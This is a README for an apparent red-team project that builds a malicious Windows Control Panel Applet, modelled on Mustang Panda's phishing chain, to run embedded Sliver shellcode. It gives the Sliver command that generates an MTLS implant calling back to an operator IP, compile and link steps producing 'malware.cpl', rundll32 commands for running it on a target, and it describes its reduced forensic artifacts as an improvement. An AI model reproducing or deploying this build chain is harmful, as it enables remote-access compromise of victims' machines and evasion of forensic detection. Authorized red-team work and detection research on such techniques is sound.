# CPL Control Panel Applet Project

## Overview
This project creates a malicious Control Panel Applet (.cpl) that executes embedded shellcode when loaded by the Windows Control Panel. The implementation mimics TTPs from the Mustang Panda APT group's phishing campaigns, specifically improving upon their ISO→LNK→PDF→CPL attack chain by embedding shellcode as a binary resource rather than storing it as a separate file.

## Inspiration: Mustang Panda APT Campaign
This project is inspired by [Mustang Panda's European Commission-themed campaign](https://blog.eclecticiq.com/mustang-panda-apt-group-uses-european-commission-themed-lure-to-deliver-plugx-malware) where they used:
- ISO files containing malicious LNK shortcuts
- Hidden directories with CPL files and shellcode
- DLL hijacking techniques for execution

**Our Improvement**: Instead of storing shellcode as separate files (like Mustang Panda's `LMIGuardianDat.dat`), we embed it directly as a binary resource within the CPL, reducing the attack surface and simplifying deployment.

## Project Structure
```
cpl/
├── cpl.c              # Main CPL source code
├── resources.rc       # Resource script defining embedded binary
├── resource.bin      # Shellcode/payload binary (generated separately)
├── .gitignore        # Git ignore file
└── README.md         # This file
```

## Shellcode Generation (Sliver)
First, generate your shellcode payload using Sliver:

```bash
# Generate shellcode for Windows MTLS implant
generate --mtls <your_ip> --os windows --skip-symbols -f shellcode -s resource.bin
```

Replace `<your_ip>` with your Sliver server IP address. This will create `resource.bin` containing the shellcode payload.

## Build Instructions
1. Generate shellcode using Sliver (see above)
2. Ensure `resource.bin` is in the cpl directory
3. Ensure you have Visual Studio Build Tools or Visual Studio installed
4. Open a Developer Command Prompt
5. Navigate to the cpl directory

### Compilation Steps
```batch
# Compile the resource file
rc resources.rc

# Compile the C source
cl /c cpl.c

# Link to create the CPL
link /DLL /OUT:malware.cpl cpl.obj resources.res kernel32.lib user32.lib shell32.lib
```

**Note**: A proper build script is work in progress. The above manual compilation steps should work with Visual Studio's compiler toolchain.

## Usage
- Copy `malware.cpl` to a target system
- Execute via: `rundll32.exe shell32.dll,Control_RunDLL malware.cpl`
- Or place in System32 and run through Control Panel

## Technical Details
- **Attack Vector**: Control Panel Applet execution (T1218.002)
- **Payload Delivery**: Embedded binary resource (SHELLCODE1) - improvement over Mustang Panda's separate file approach
- **Execution Method**: VirtualProtect + direct function call
- **Evasion**: Resource embedding reduces file artifacts compared to traditional separate shellcode files
- **MITRE ATT&CK Techniques**:
  - T1218.002: System Binary Proxy Execution (Control Panel)
  - T1055: Process Injection (memory execution)
  - T1027: Obfuscated Files or Information (embedded resources)

## Security Warning
This tool is for authorized penetration testing and red team exercises only. Ensure proper authorization before deployment.

## Files Included
- Source code and build artifacts
- Resource definitions
- Shellcode payload (resource.bin - generated separately)

## Mustang Panda Campaign Reference
Based on the analysis from [EclecticIQ's research](https://blog.eclecticiq.com/mustang-panda-apt-group-uses-european-commission-themed-lure-to-deliver-plugx-malware), Mustang Panda's original attack chain involved:

1. **ISO Image** containing malicious LNK file disguised as "draft letter to European Commission RUSSIAN OIL PRICE CAP sg de.doc"
2. **LNK Shortcut** executing: `C:\Windows\System32\cmd.exe /q /c "System Volume Information\ \test2022.ucp"`
3. **DLL Hijacking** using legitimate `LMIGuardianSvc.exe` to load malicious `LMIGuardianDll.dll`
4. **Separate Shellcode File** `LMIGuardianDat.dat` containing XOR-encrypted PlugX malware

**Our Enhancement**: By embedding shellcode as a resource, we eliminate the need for separate `.dat` files, reducing forensic artifacts and simplifying the attack chain while maintaining the same execution vector. 